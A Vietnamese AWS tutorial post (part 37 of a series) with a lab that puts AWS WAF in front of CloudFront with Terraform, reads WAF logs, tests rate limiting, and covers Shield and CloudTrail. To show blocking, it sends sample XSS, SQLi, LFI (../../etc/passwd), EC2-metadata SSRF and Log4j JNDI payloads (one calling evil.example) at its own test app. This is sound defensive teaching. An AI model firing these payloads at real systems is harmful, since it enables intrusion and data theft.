---
layout: post
title:  "260. AWS cho backend developer (Bài 37: Các lớp bảo vệ: WAF, Shield, CloudTrail, GuardDuty, Config và những dịch vụ bảo mật khác)."
date:   2026-11-30 14:00:00 +0700
author: thach
categories: [Coding, DevOps]
tags: [AWS, WAF, Shield, CloudTrail, GuardDuty, AWS Config, Security Hub, Terraform]
image: assets/images/post_356/aws.jpg
series: aws-services
series_order: 37
---
Tới Bài 36, todo app đã có HTTPS, đăng nhập, mã hoá, IAM role cho từng phần. Những thứ đó bảo vệ app khỏi người không có quyền, nhưng chưa trả lời được vài câu hỏi khác. Ai đó gửi hàng nghìn request mỗi phút hay nhét đoạn SQL vào query string thì sao? Ai đã mở port 22 ra Internet hôm qua? Có máy nào trong account đang nói chuyện với máy chủ đào coin không? Có security group nào đang mở rộng hơn quy định không?

AWS có một nhóm dịch vụ, mỗi dịch vụ trả lời một câu hỏi như vậy. Đề thi SAA rất thích hỏi "dùng dịch vụ nào cho tình huống này", vì tên chúng dễ nhầm với nhau. Bài này làm lab thật với bốn dịch vụ quan trọng nhất cho backend developer: **AWS WAF** đặt trước CloudFront của todo app, **CloudTrail** ghi lại mọi lời gọi API, **GuardDuty** phát hiện mối đe doạ, **AWS Config** kiểm tra cấu hình theo quy tắc. Các dịch vụ còn lại (Shield, Inspector, Macie, Security Hub, Detective, Firewall Manager) được giải thích đủ để chọn đúng khi đi thi.

> **Trong bài này**
> - **Bạn sẽ làm được:** đặt AWS WAF trước CloudFront bằng Terraform với managed rule group và rule giới hạn tốc độ; đọc log WAF để biết rule nào đã chặn request; chuyển một rule sang chế độ đếm khi nó chặn nhầm; tra CloudTrail event history và tạo trail ghi log vào S3; bật GuardDuty và đọc finding; dùng AWS Config phát hiện security group mở SSH ra Internet; phân biệt mười dịch vụ bảo mật hay gặp trong đề.
> - **Thời gian:** khoảng 1,5 giờ.
> - **Chi phí:** WAF tính 5 USD mỗi web ACL mỗi tháng, 1 USD mỗi rule (mỗi managed rule group tính là một rule), 0,60 USD mỗi triệu request, tất cả chia theo giờ: web ACL 5 rule trong vài giờ hết vài cent. CloudTrail: bản đầu tiên của management event không tính tiền, chỉ trả tiền S3. GuardDuty có 30 ngày dùng thử. Config: 0,003 USD mỗi configuration item, 0,001 USD mỗi lần đánh giá rule. Cộng hạ tầng app như Bài 36, cả lab khoảng 0,5 USD.
> - **Cần có:** todo app của Bài 36 đang chạy (`infra/web`, `infra/asg`, `infra/auth`...).
> - **Đề thi SAA-C03:** thuộc D1 (bảo mật). Đề hay hỏi: chặn SQL injection, XSS, giới hạn request theo IP, chặn theo quốc gia; chống DDoS; ai đã làm gì trên account; phát hiện hành vi bất thường; kiểm tra tuân thủ cấu hình; tìm dữ liệu nhạy cảm trong S3; quét lỗ hổng.

> **Thuật ngữ trong bài**
> - **Web ACL** (web access control list): danh sách rule của AWS WAF, gắn vào CloudFront, ALB, API Gateway, AppSync, Cognito, App Runner hoặc Verified Access.
> - **Managed rule group**: bộ rule do AWS hoặc nhà cung cấp trên Marketplace viết sẵn và tự cập nhật.
> - **WCU** (web ACL capacity unit): đơn vị đo độ nặng của rule khi WAF xét request.
> - **Management event**: lời gọi API thay đổi hoặc đọc cấu hình tài nguyên (tạo security group, xoá user pool...). **Data event**: thao tác trên dữ liệu bên trong tài nguyên (đọc object S3, gọi Lambda...).
> - **Trail**: cấu hình của CloudTrail để ghi event lâu dài vào S3 (và CloudWatch Logs nếu muốn).
> - **Finding**: một phát hiện của dịch vụ bảo mật (GuardDuty, Inspector, Macie...), có loại, mức độ nghiêm trọng và tài nguyên liên quan.
> - **Configuration item**: bản ghi trạng thái cấu hình của một tài nguyên tại một thời điểm, do AWS Config ghi lại mỗi khi tài nguyên thay đổi.

#### 1. Mỗi dịch vụ trả lời một câu hỏi

Trước khi làm lab, đây là bản đồ của cả nhóm. Nhớ câu hỏi mỗi dịch vụ trả lời là đủ để loại đáp án sai trong đa số câu hỏi thi:

| Dịch vụ | Câu hỏi nó trả lời | Làm việc ở đâu | Lab bài này |
|---|---|---|---|
| AWS WAF | Request HTTP này có độc hại không, có nên chặn không? | Lớp 7, trước CloudFront, ALB, API Gateway... | Có |
| AWS Shield | Có đang bị DDoS không, chống thế nào? | Lớp 3, 4 (Standard) và lớp 7 (Advanced, cùng WAF) | Không (Standard tự bật) |
| AWS Firewall Manager | Làm sao áp cùng một bộ rule WAF, security group, Shield cho mọi account trong Organization? | Nhiều account | Không |
| CloudTrail | Ai đã gọi API nào, lúc nào, từ đâu? | Toàn account | Có |
| GuardDuty | Có dấu hiệu bị tấn công hay bị chiếm quyền không? | Đọc CloudTrail, VPC Flow Logs, DNS log... | Có |
| AWS Config | Cấu hình tài nguyên có đúng quy định không, và đã thay đổi thế nào theo thời gian? | Toàn account | Có |
| Amazon Inspector | Máy EC2, image ECR, hàm Lambda có lỗ hổng phần mềm (CVE) không? | Bên trong workload | Bài 38 (ECR) |
| Amazon Macie | Trong S3 có dữ liệu nhạy cảm (thẻ tín dụng, số CMND, thông tin cá nhân) không? | S3 | Không |
| AWS Security Hub | Tổng hợp mọi phát hiện ở một chỗ, chấm điểm theo chuẩn bảo mật | Toàn account, nhiều account | Không |
| Amazon Detective | Một finding cụ thể: chuyện gì đã xảy ra trước và sau, liên quan những gì? | Điều tra sau khi có finding | Không |

#### 2. AWS WAF trước CloudFront

##### 2.1. Trước khi có WAF

Script `attack.sh` gửi vài request "xấu" quen thuộc tới trang todo và in mã HTTP. Chạy khi chưa có WAF:

```text
$ DOMAIN=example.com bash attack.sh
200  bình thường: GET /api/info
200  XSS trong query: /?q=<script>alert(1)</script>
404  SQLi trong query: /api/info?id=1' OR '1'='1
200  Log4j trong header: ${jndi:ldap://...}
200  không có User-Agent
401  body 10 KB: POST /api/todos
```

Mọi request đều tới được app. Đoạn `<script>` trong query string về tới S3 (trang tĩnh trả 200), câu SQL `' OR '1'='1` về tới todo API (API trả 404 vì không có route đó), chuỗi Log4j `${jndi:ldap://...}` trong header đi thẳng vào máy app. Todo API viết bằng Python, không dùng Log4j và không ghép SQL, nên các request này vô hại với nó. Nhưng việc chặn chúng ngay ở cửa có ba lợi ích: app không phải tự lo mọi kiểu tấn công đã biết, request rác không tốn CPU của máy app, và khi một lỗ hổng mới được công bố (như Log4Shell năm 2021), AWS cập nhật managed rule trong vài giờ, trước khi bạn kịp vá code.

##### 2.2. Web ACL hoạt động thế nào

Web ACL là một danh sách rule. Mỗi request đi qua các rule theo **priority** từ nhỏ đến lớn. Rule đầu tiên khớp và có action **Block** hoặc **Allow** kết thúc việc xét: request bị chặn (trả 403) hoặc được cho qua ngay. Rule có action **Count** chỉ ghi nhận rồi để request đi tiếp tới rule sau; **CAPTCHA** và **Challenge** bắt trình duyệt chứng minh là người hoặc là trình duyệt thật. Không rule nào kết thúc thì **default action** quyết định, thường là Allow.

Rule có ba loại chính:

- **Managed rule group**: bộ rule viết sẵn. Của AWS miễn phí phần nội dung (chỉ tính 1 USD mỗi tháng như một rule), trừ vài bộ có phí riêng như Bot Control, Fraud Control.
- **Rule tự viết**: khớp theo IP (IP set), quốc gia (geo match), chuỗi hay regex trong URI, header, query, body, kích thước request, hoặc SQLi và XSS.
- **Rate-based rule**: đếm request theo IP (hoặc theo header, cookie...) trong một cửa sổ thời gian, vượt ngưỡng thì áp action.

Web ACL gắn vào CloudFront phải tạo với scope `CLOUDFRONT` ở `us-east-1`, giống chứng chỉ ACM của CloudFront ở Bài 26. Web ACL cho ALB, API Gateway, Cognito user pool thì tạo ở cùng region với tài nguyên (scope `REGIONAL`).

##### 2.3. Terraform

Stack mới `infra/waf` dùng provider ở `us-east-1`. Web ACL có năm rule. Rule đầu và rule giới hạn tốc độ:

```hcl
resource "aws_wafv2_web_acl" "todo" {
  name        = "todo-web-acl"
  description = "WAF cho todo.example.com"
  scope       = "CLOUDFRONT"

  default_action {
    allow {}
  }

  # 1. IP có tiếng xấu (botnet, nguồn tấn công) theo danh sách của AWS
  rule {
    name     = "ip-reputation"
    priority = 10
    override_action {
      none {} # giữ nguyên action của rule group (Block)
    }
    statement {
      managed_rule_group_statement {
        vendor_name = "AWS"
        name        = "AWSManagedRulesAmazonIpReputationList"
      }
    }
    visibility_config {
      cloudwatch_metrics_enabled = true
      metric_name                = "ip-reputation"
      sampled_requests_enabled   = true
    }
  }

  # 2. Giới hạn tốc độ: mỗi IP tối đa var.rate_limit request tới /api/ trong 60 giây
  rule {
    name     = "api-rate-limit"
    priority = 20
    action {
      block {}
    }
    statement {
      rate_based_statement {
        limit                 = var.rate_limit
        evaluation_window_sec = 60
        aggregate_key_type    = "IP"
        scope_down_statement {
          byte_match_statement {
            search_string         = "/api/"
            positional_constraint = "STARTS_WITH"
            field_to_match {
              uri_path {}
            }
            text_transformation {
              priority = 0
              type     = "NONE"
            }
          }
        }
      }
    }
    visibility_config {
      cloudwatch_metrics_enabled = true
      metric_name                = "api-rate-limit"
      sampled_requests_enabled   = true
    }
  }

```

Ba rule còn lại cùng dạng với rule `ip-reputation`, chỉ khác tên rule group: `AWSManagedRulesCommonRuleSet` (priority 30), `AWSManagedRulesKnownBadInputsRuleSet` (40), `AWSManagedRulesSQLiRuleSet` (50). Cuối file là phần ghi log:

```hcl
# Log đầy đủ từng request WAF xét. Tên log group bắt buộc bắt đầu bằng aws-waf-logs-
resource "aws_cloudwatch_log_group" "waf" {
  name              = "aws-waf-logs-todo"
  retention_in_days = 1
}

resource "aws_wafv2_web_acl_logging_configuration" "todo" {
  resource_arn            = aws_wafv2_web_acl.todo.arn
  log_destination_configs = [aws_cloudwatch_log_group.waf.arn]
}
```

| Tham số | Nghĩa là gì | Chọn gì trong lab | Khi nào nên đổi |
|---|---|---|---|
| `scope` | Web ACL dùng cho CloudFront hay cho tài nguyên trong một region | `CLOUDFRONT`, tạo ở `us-east-1` | Gắn vào ALB, API Gateway: `REGIONAL`, cùng region với tài nguyên |
| `default_action` | Request không khớp rule nào thì làm gì | `allow` | App nội bộ chỉ cho vài IP: `block`, rồi thêm rule Allow cho IP set |
| `priority` | Thứ tự xét rule | Cách nhau 10 để sau này chèn rule vào giữa | Rule rẻ và hay khớp (IP xấu, rate limit) nên đặt trước |
| `override_action { none {} }` | Giữ action của từng rule trong rule group | `none`: rule nào trong group chặn thì chặn | Thử một rule group mới: `count {}` cho cả group, xem log vài ngày rồi mới bật chặn |
| `rate_based_statement.limit` | Số request tối đa trong một cửa sổ | 100 (tối thiểu là 10) | Theo lưu lượng thật: đo số request bình thường của một người dùng rồi nhân lên vài lần |
| `evaluation_window_sec` | Độ dài cửa sổ đếm | 60 giây | 120, 300 (mặc định), 600 giây |
| `aggregate_key_type` | Đếm theo cái gì | `IP` | Sau proxy hay NAT của công ty: `FORWARDED_IP`, hoặc `CUSTOM_KEYS` (theo header, cookie, token) |
| `scope_down_statement` | Chỉ đếm những request khớp điều kiện | Chỉ đường dẫn `/api/` | Bỏ đi để đếm mọi request; hoặc chỉ đếm `/login` để chống dò mật khẩu |
| `visibility_config` | Metric CloudWatch và sampled request cho từng rule | Bật hết | Không có lý do tắt |
| Log group | Nơi nhận log đầy đủ | `aws-waf-logs-todo`, giữ 1 ngày | Production: giữ lâu hơn, hoặc gửi vào S3 hay Firehose; tên phải bắt đầu bằng `aws-waf-logs-` |

```bash
terraform -chdir=infra/waf init
terraform -chdir=infra/waf apply
```

```text
aws_cloudwatch_log_group.waf: Creating...
aws_wafv2_web_acl.todo: Creating...
aws_cloudwatch_log_group.waf: Creation complete after 3s [id=aws-waf-logs-todo]
aws_wafv2_web_acl.todo: Creation complete after 5s [id=65f5bc88-9737-49c2-a657-1233e95d760d]
aws_wafv2_web_acl_logging_configuration.todo: Creating...
aws_wafv2_web_acl_logging_configuration.todo: Creation complete after 1s [id=arn:aws:wafv2:us-east-1:111122223333:global/webacl/todo-web-acl/65f5bc88-9737-49c2-a657-1233e95d760d]
Apply complete! Resources: 3 added, 0 changed, 0 destroyed.
Outputs:
web_acl_arn = "arn:aws:wafv2:us-east-1:111122223333:global/webacl/todo-web-acl/65f5bc88-9737-49c2-a657-1233e95d760d"
web_acl_capacity = 1129
```

`web_acl_capacity = 1129` là tổng WCU của web ACL. Mỗi rule group có WCU cố định:

```text
$ for g in AWSManagedRulesAmazonIpReputationList AWSManagedRulesCommonRuleSet AWSManagedRulesKnownBadInputsRuleSet AWSManagedRulesSQLiRuleSet; do
    echo "$g $(aws wafv2 describe-managed-rule-group --region us-east-1 --scope CLOUDFRONT --vendor-name AWS --name $g --query Capacity)"; done
AWSManagedRulesAmazonIpReputationList 25
AWSManagedRulesCommonRuleSet 700
AWSManagedRulesKnownBadInputsRuleSet 200
AWSManagedRulesSQLiRuleSet 200
```

Bốn rule group cộng lại 1125 WCU, phần còn lại là rule giới hạn tốc độ. Một web ACL tối đa 5000 WCU; với cách tính giá hiện tại, phần vượt 1500 WCU bị tính thêm tiền cho mỗi request, nên chọn rule group theo đúng nhu cầu, đừng bật hết cho chắc. Bộ `CommonRuleSet` gồm các rule sau, tên rule cho biết nó kiểm cái gì ở phần nào của request:

```text
$ aws wafv2 describe-managed-rule-group --region us-east-1 --scope CLOUDFRONT --vendor-name AWS --name AWSManagedRulesCommonRuleSet --query "Rules[].Name" --output text | tr "\t" "\n"
NoUserAgent_HEADER
UserAgent_BadBots_HEADER
SizeRestrictions_QUERYSTRING
SizeRestrictions_Cookie_HEADER
SizeRestrictions_BODY
SizeRestrictions_URIPATH
EC2MetaDataSSRF_BODY
EC2MetaDataSSRF_COOKIE
EC2MetaDataSSRF_URIPATH
EC2MetaDataSSRF_QUERYARGUMENTS
GenericLFI_QUERYARGUMENTS
GenericLFI_URIPATH
GenericLFI_BODY
RestrictedExtensions_URIPATH
RestrictedExtensions_QUERYARGUMENTS
GenericRFI_QUERYARGUMENTS
GenericRFI_BODY
GenericRFI_URIPATH
CrossSiteScripting_COOKIE
CrossSiteScripting_QUERYARGUMENTS
CrossSiteScripting_BODY
CrossSiteScripting_URIPATH
```

##### 2.4. Gắn web ACL vào CloudFront

CloudFront nhận web ACL qua tham số `web_acl_id` (với WAF bản mới, giá trị là ARN của web ACL). Trong `infra/web/cloudfront.tf` thêm:

```hcl
  # Bài 37: web ACL của AWS WAF (stack infra/waf, us-east-1). Rỗng: không có WAF.
  web_acl_id = var.web_acl_arn != "" ? var.web_acl_arn : null
```

và biến `web_acl_arn` trong `variables.tf`, giá trị lấy từ output của `infra/waf`. Plan báo hai thay đổi: distribution, và bucket policy vì Terraform chỉ biết nội dung policy sau khi distribution được cập nhật. Khi apply, policy ra giống hệt cũ nên chỉ distribution thật sự đổi:

```text
$ terraform -chdir=infra/web apply
...
aws_cloudfront_distribution.web: Modifications complete after 35s
Apply complete! Resources: 0 added, 1 changed, 0 destroyed.
```

Gắn WAF vào ALB thì dùng `aws_wafv2_web_acl_association` với ARN của ALB. Với todo app, gắn ở CloudFront là đủ: Bài 27 đã chặn mọi request tới ALB không đi qua CloudFront, và chặn ở edge thì request xấu không bao giờ tới region của bạn.

##### 2.5. Sau khi có WAF

```text
$ DOMAIN=example.com bash attack.sh
200  bình thường: GET /api/info
403  XSS trong query: /?q=<script>alert(1)</script>
403  SQLi trong query: /api/info?id=1' OR '1'='1
403  Log4j trong header: ${jndi:ldap://...}
403  không có User-Agent
403  body 10 KB: POST /api/todos
```

Request bình thường vẫn qua, mọi request xấu bị chặn với 403. Thêm hai kiểu nữa: đọc file hệ thống qua tham số (LFI) và lừa server gọi địa chỉ metadata của EC2 (SSRF):

```text
$ curl -s -o /dev/null -w "%{http_code}\n" "$U/api/info?file=../../etc/passwd"
403
$ curl -s -o /dev/null -w "%{http_code}\n" "$U/api/info?next=http://169.254.169.254/latest/meta-data/"
403
```

Request bị chặn nhận trang lỗi mặc định của CloudFront (`403 ERROR ... Request blocked.`). Muốn trả nội dung riêng, ví dụ JSON `{"error":"blocked"}` cho `/api/*`, dùng **custom response** trong action Block của rule.

##### 2.6. Rule nào đã chặn: đọc log WAF

Log WAF ghi mọi request mà web ACL xét. Đếm số request bị chặn theo rule bằng CloudWatch Logs Insights:

```text
$ aws logs start-query --region us-east-1 --log-group-name aws-waf-logs-todo --start-time $START --end-time $END \
    --query-string 'filter action = "BLOCK" | stats count(*) as n by terminatingRuleId'
$ aws logs get-query-results --region us-east-1 --query-id $QID | jq -c '.results[] | map({(.field): .value}) | add'
{"terminatingRuleId":"api-rate-limit","n":"289"}
{"terminatingRuleId":"common","n":"7"}
{"terminatingRuleId":"known-bad-inputs","n":"1"}
{"terminatingRuleId":"sqli","n":"1"}

$ aws logs filter-log-events --region us-east-1 --log-group-name aws-waf-logs-todo --filter-pattern '{ $.action = "BLOCK" && $.terminatingRuleId != "api-rate-limit" }' \
    --query "events[].message" --output json | jq -r '.[] | fromjson | [.terminatingRuleId, (.ruleGroupList[] | select(.terminatingRule) | .terminatingRule.ruleId), .httpRequest.httpMethod, .httpRequest.uri] | @tsv'
common	CrossSiteScripting_QUERYARGUMENTS	GET	/
sqli	SQLi_QUERYARGUMENTS	GET	/api/info
known-bad-inputs	Log4JRCE_HEADER	GET	/api/info
common	NoUserAgent_HEADER	GET	/api/info
common	SizeRestrictions_BODY	POST	/api/todos
common	GenericLFI_QUERYARGUMENTS	GET	/api/info
common	EC2MetaDataSSRF_QUERYARGUMENTS	GET	/api/info
common	GenericLFI_QUERYARGUMENTS	GET	/api/info
common	CrossSiteScripting_QUERYARGUMENTS	HEAD	/
```

Mỗi dòng ở phần hai cho biết rule nào trong web ACL (`common`, `sqli`...) và rule nào bên trong rule group (`CrossSiteScripting_QUERYARGUMENTS`, `Log4JRCE_HEADER`...) đã chặn request. Đây là thông tin bạn cần khi người dùng báo "tôi bị 403": tìm request của họ trong log, xem rule nào chặn, rồi quyết định sửa app hay nới rule. Một bản ghi đầy đủ trông như sau (bỏ bớt trường):

```text
$ aws logs filter-log-events --region us-east-1 --log-group-name aws-waf-logs-todo --filter-pattern '{ $.terminatingRuleId = "known-bad-inputs" }' \
    --query "events[0].message" --output text | jq '{timestamp, action, terminatingRuleId, httpSourceName, httpSourceId, ruleGroupList: [.ruleGroupList[] | select(.terminatingRule) | {ruleGroupId, terminatingRule}], httpRequest: (.httpRequest | {clientIp, country, httpMethod, uri, headers: [.headers[] | select(.name != "host")]})}'
{
  "timestamp": 1797229675793,
  "action": "BLOCK",
  "terminatingRuleId": "known-bad-inputs",
  "httpSourceName": "CF",
  "httpSourceId": "E1V04O1XF81N25",
  "ruleGroupList": [
    {
      "ruleGroupId": "AWS#AWSManagedRulesKnownBadInputsRuleSet",
      "terminatingRule": {
        "ruleId": "Log4JRCE_HEADER",
        "action": "BLOCK",
        "ruleMatchDetails": null
      }
    }
  ],
  "httpRequest": {
    "clientIp": "2001:ee0:x:x:x:x:x:x",
    "country": "VN",
    "httpMethod": "GET",
    "uri": "/api/info",
    "headers": [
      {
        "name": "user-agent",
        "value": "curl/8.7.1"
      },
      {
        "name": "accept",
        "value": "*/*"
      },
      {
        "name": "x-api-version",
        "value": "${jndi:ldap://evil.example/a}"
      }
    ]
  }
}
```

`httpSourceName: CF` cho biết request đến từ CloudFront, `httpSourceId` là id của distribution, `country` là quốc gia theo IP. Log có cả header của request: nếu app nhận token hay cookie phiên qua header, cấu hình **redacted fields** trong logging configuration để WAF che chúng đi.

Console có trang **Traffic overview** tổng hợp các con số này mà không cần viết query:

![Traffic overview của web ACL](/assets/images/post_260/console-02-traffic.jpg)

Và tab **Rules** cho thấy năm rule theo đúng priority:

![Các rule của todo-web-acl](/assets/images/post_260/console-01-rules.jpg)

##### 2.7. Giới hạn tốc độ

Script `rate.sh` gọi `/api/info` liên tục khoảng 3 request mỗi giây trong 150 giây (khoảng 170 request mỗi phút, vượt ngưỡng 100) và in số request theo mã HTTP mỗi 10 giây:

```text
$ DOMAIN=example.com bash rate.sh
  0s- 10s  200:  27  403:   0
 10s- 20s  200:  28  403:   0
 20s- 30s  200:  28  403:   0
 30s- 40s  200:  27  403:   0
 40s- 50s  200:  28  403:   0
 50s- 60s  200:  16  403:  13
 60s- 70s  200:   0  403:  32
 70s- 80s  200:   0  403:  30
 80s- 90s  200:   0  403:  31
 90s-100s  200:   0  403:  31
100s-110s  200:   0  403:  30
110s-120s  200:   0  403:  31
120s-130s  200:   0  403:  30
130s-140s  200:   0  403:  31
140s-150s  200:   0  403:  30
```

Khoảng 55 giây đầu mọi request đều qua (khoảng 150 request), rồi WAF bắt đầu chặn IP này. Rate-based rule không chặn đúng ở request thứ 101: WAF cập nhật số đếm theo chu kỳ, nên luôn có một khoảng trễ và vài chục request vượt ngưỡng vẫn lọt qua. Rate limit của WAF hợp để chặn lưu lượng lớn bất thường (bot, dò mật khẩu, DDoS lớp 7), không hợp để đếm chính xác hạn mức gọi API cho từng khách hàng; việc đó là của API Gateway usage plan (Bài 43) hoặc của app. Khi IP giảm tốc xuống dưới ngưỡng, WAF tự bỏ chặn: một phút sau khi script dừng, `curl /api/info` lại trả 200.

##### 2.8. Rule chặn nhầm: chuyển sang Count

Request cuối trong `attack.sh` là một POST hợp lệ có body 10 KB, bị rule `SizeRestrictions_BODY` chặn vì body lớn hơn 8 KB. Giả sử app thật sự cần nhận body lớn (ghi chú dài, file nhỏ dạng base64). Thay vì bỏ cả bộ `CommonRuleSet`, ta chỉ đổi action của đúng rule đó thành Count:

```hcl
      managed_rule_group_statement {
        vendor_name = "AWS"
        name        = "AWSManagedRulesCommonRuleSet"

        # API nhận body lớn hơn 8 KB là hợp lệ (ví dụ ghi chú dài): rule này chỉ đếm, không chặn
        rule_action_override {
          name = "SizeRestrictions_BODY"
          action_to_use {
            count {}
          }
        }
      }
```

Sau `terraform apply` (`0 added, 1 changed`), gửi lại request đó:

```text
$ curl -s -o /dev/null -w "%{http_code}\n" -X POST -H "Content-Type: application/json" --data "{\"title\":\"<10 KB chữ a>\"}" $U/api/todos
403    (13:34:32, vài giây sau apply)
401    (13:34:47)
$ aws logs filter-log-events --region us-east-1 --log-group-name aws-waf-logs-todo --start-time $(( ($(date +%s) - 300) * 1000 )) \
    --filter-pattern '{ $.httpRequest.httpMethod = "POST" }' --query "events[-1].message" --output text \
  | jq -c '{action, terminatingRuleId, counted: [.ruleGroupList[] | select(.nonTerminatingMatchingRules != null and .nonTerminatingMatchingRules != []) | .nonTerminatingMatchingRules[] | {ruleId, action}]}'
{"action":"ALLOW","terminatingRuleId":"Default_Action","counted":[{"ruleId":"SizeRestrictions_BODY","action":"COUNT"}]}
```

Thay đổi của web ACL mất vài chục giây để tới mọi edge location. Sau đó request tới được todo API (401 vì không có token, đúng như mong đợi), và log ghi `SizeRestrictions_BODY` với action `COUNT`: bạn vẫn thấy rule này khớp bao nhiêu lần, chỉ là nó không chặn nữa. Một chi tiết cần biết: với CloudFront, WAF chỉ xét 16 KB đầu của body theo mặc định (ALB là 8 KB, tối đa 64 KB và phải trả thêm). Phần body sau giới hạn đó WAF không nhìn thấy.

#### 3. AWS Shield: chống DDoS

DDoS (distributed denial of service) là tấn công làm sập dịch vụ bằng lưu lượng khổng lồ từ rất nhiều máy. Có hai lớp: lớp mạng và giao vận (lớp 3, 4: SYN flood, UDP reflection, hàng trăm Gbps rác) và lớp ứng dụng (lớp 7: hàng triệu request HTTP trông hợp lệ).

**Shield Standard** tự bật cho mọi account, miễn phí, không cần cấu hình. Nó chống các kiểu DDoS lớp 3 và 4 phổ biến cho mọi tài nguyên AWS, mạnh nhất ở CloudFront và Route 53 vì hai dịch vụ này chạy trên mạng edge rất rộng của AWS. Todo app đang được Shield Standard bảo vệ từ Bài 26 mà ta không làm gì.

**Shield Advanced** giá 3.000 USD mỗi tháng, cam kết 1 năm (một khoản cho cả Organization), cộng phí data transfer. Nó thêm:

- Phát hiện và giảm thiểu DDoS tinh vi hơn cho CloudFront, Route 53, Global Accelerator, ALB, CLB và Elastic IP (EC2, NLB).
- Đội **Shield Response Team (SRT)** hỗ trợ 24/7 trong lúc bị tấn công (cần gói Business Support trở lên).
- **Cost protection**: hoàn lại chi phí scale (EC2, ELB, CloudFront...) phát sinh do bị DDoS.
- Phí AWS WAF cho tài nguyên được bảo vệ đã nằm trong giá, và tự tạo rule WAF giảm thiểu DDoS lớp 7.

DDoS lớp 7 thì Shield Standard không đủ: cần WAF với rate-based rule (mục 2.7) hoặc Shield Advanced. Đề thi hay ghép: "bảo vệ khỏi DDoS, cần đội hỗ trợ và bảo vệ chi phí" là Shield Advanced; "chặn request HTTP độc hại, giới hạn theo IP" là WAF.

#### 4. CloudTrail: ai đã làm gì

##### 4.1. Event history: 90 ngày, không cần cấu hình

Mọi lời gọi API tới AWS (từ console, CLI, SDK, hay chính các dịch vụ AWS gọi nhau) đều sinh một **event** trong CloudTrail. Management event của 90 ngày gần nhất luôn xem được trong **Event history**, miễn phí, không cần bật gì. Ở Bài 36 tôi đã xoá vài user pool; hỏi CloudTrail xem:

```text
$ aws cloudtrail lookup-events --region ap-southeast-1 --lookup-attributes AttributeKey=EventName,AttributeValue=DeleteUserPool \
    --query "Events[].{Time:EventTime,User:Username,Event:EventName,Resource:Resources[0].ResourceName}" --output table
----------------------------------------------------------------------
|                            LookupEvents                            |
+-----------------+-----------+-----------------------------+--------+
|      Event      | Resource  |            Time             | User   |
+-----------------+-----------+-----------------------------+--------+
|  DeleteUserPool |  None     |  2026-12-14T13:12:31+07:00  | <user> |
|  DeleteUserPool |  None     |  2026-12-14T13:12:23+07:00  | <user> |
|  DeleteUserPool |  None     |  2026-12-14T13:12:18+07:00  | <user> |
|  DeleteUserPool |  None     |  2026-12-14T13:12:01+07:00  | <user> |
+-----------------+-----------+-----------------------------+--------+
```

Bốn lần `DeleteUserPool` trong khi tôi chỉ xoá thành công hai user pool. Event history ghi cả những lời gọi thất bại. Xem chi tiết trong trường `CloudTrailEvent`, chuỗi JSON đầy đủ của event:

```text
$ aws cloudtrail lookup-events --region ap-southeast-1 --lookup-attributes AttributeKey=EventName,AttributeValue=DeleteUserPool \
    --query "Events[].CloudTrailEvent" --output json | jq -r '.[] | fromjson | [.eventTime, .userIdentity.principalId, .sourceIPAddress, .requestParameters.userPoolId, (.errorCode // "OK")] | @tsv'
2026-12-14T06:12:31Z	AROAEXAMPLEID:<user>	2001:ee0:x:x:x:x:x:x	ap-southeast-1_r9qIW4aaW	OK
2026-12-14T06:12:23Z	AROAEXAMPLEID:<user>	2001:ee0:x:x:x:x:x:x	ap-southeast-1_r9qIW4aaW	InvalidParameterException
2026-12-14T06:12:18Z	AROAEXAMPLEID:<user>	2001:ee0:x:x:x:x:x:x	ap-southeast-1_KHI70110p	OK
2026-12-14T06:12:01Z	AROAEXAMPLEID:<user>	2001:ee0:x:x:x:x:x:x	ap-southeast-1_r9qIW4aaW	InvalidParameterException
```

Hai lần `InvalidParameterException` chính là hai lần bị từ chối ở Bài 36 mục 2 (deletion protection, rồi còn domain). Mỗi event có ai gọi (`userIdentity`), từ IP nào, lúc nào, tham số gì và kết quả ra sao. Đây là nguồn đầu tiên cần xem khi có câu hỏi "ai đã xoá cái này", "security group này bị mở từ bao giờ".

##### 4.2. Trail: lưu lâu dài vào S3

Event history chỉ giữ 90 ngày, chỉ có management event, chỉ xem theo từng region. Để lưu lâu hơn, gom mọi region về một chỗ, hay phân tích bằng Athena, tạo một **trail**. Trail cần một bucket S3 có policy cho phép dịch vụ CloudTrail ghi vào, giới hạn bằng `aws:SourceArn` để chỉ đúng trail này được ghi:

```text
$ aws s3api create-bucket --bucket todo-trail-a1b2c3 --region ap-southeast-1 --create-bucket-configuration LocationConstraint=ap-southeast-1
{
    "Location": "http://todo-trail-a1b2c3.s3.amazonaws.com/",
    "BucketArn": "arn:aws:s3:::todo-trail-a1b2c3"
}
$ cat trail-bucket-policy.json
{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Sid": "CloudTrailAclCheck",
      "Effect": "Allow",
      "Principal": {"Service": "cloudtrail.amazonaws.com"},
      "Action": "s3:GetBucketAcl",
      "Resource": "arn:aws:s3:::todo-trail-a1b2c3",
      "Condition": {"StringEquals": {"aws:SourceArn": "arn:aws:cloudtrail:ap-southeast-1:111122223333:trail/todo-trail"}}
    },
    {
      "Sid": "CloudTrailWrite",
      "Effect": "Allow",
      "Principal": {"Service": "cloudtrail.amazonaws.com"},
      "Action": "s3:PutObject",
      "Resource": "arn:aws:s3:::todo-trail-a1b2c3/AWSLogs/111122223333/*",
      "Condition": {"StringEquals": {
        "s3:x-amz-acl": "bucket-owner-full-control",
        "aws:SourceArn": "arn:aws:cloudtrail:ap-southeast-1:111122223333:trail/todo-trail"}}
    }
  ]
}
$ aws s3api put-bucket-policy --bucket todo-trail-a1b2c3 --policy file://trail-bucket-policy.json
(không in gì: thành công)
$ aws cloudtrail create-trail --name todo-trail --s3-bucket-name todo-trail-a1b2c3 \
    --is-multi-region-trail --enable-log-file-validation --tags-list Key=Project,Value=aws-lab
{
    "Name": "todo-trail",
    "S3BucketName": "todo-trail-a1b2c3",
    "IncludeGlobalServiceEvents": true,
    "IsMultiRegionTrail": true,
    "TrailARN": "arn:aws:cloudtrail:ap-southeast-1:111122223333:trail/todo-trail",
    "LogFileValidationEnabled": true,
    "IsOrganizationTrail": false,
    "RecursiveLogging": true
}
$ aws cloudtrail start-logging --name todo-trail
(không in gì: thành công)
(bật lúc 13:27:50)
```

| Tham số | Nghĩa là gì | Chọn gì trong lab | Khi nào nên đổi |
|---|---|---|---|
| `--is-multi-region-trail` | Ghi event của mọi region vào trail này | Bật | Gần như luôn bật: kẻ tấn công thích tạo tài nguyên ở region bạn không để ý |
| `--include-global-service-events` | Ghi event của dịch vụ toàn cầu (IAM, STS, CloudFront) | Mặc định bật | Chỉ một trail trong account nên bật, để không ghi trùng |
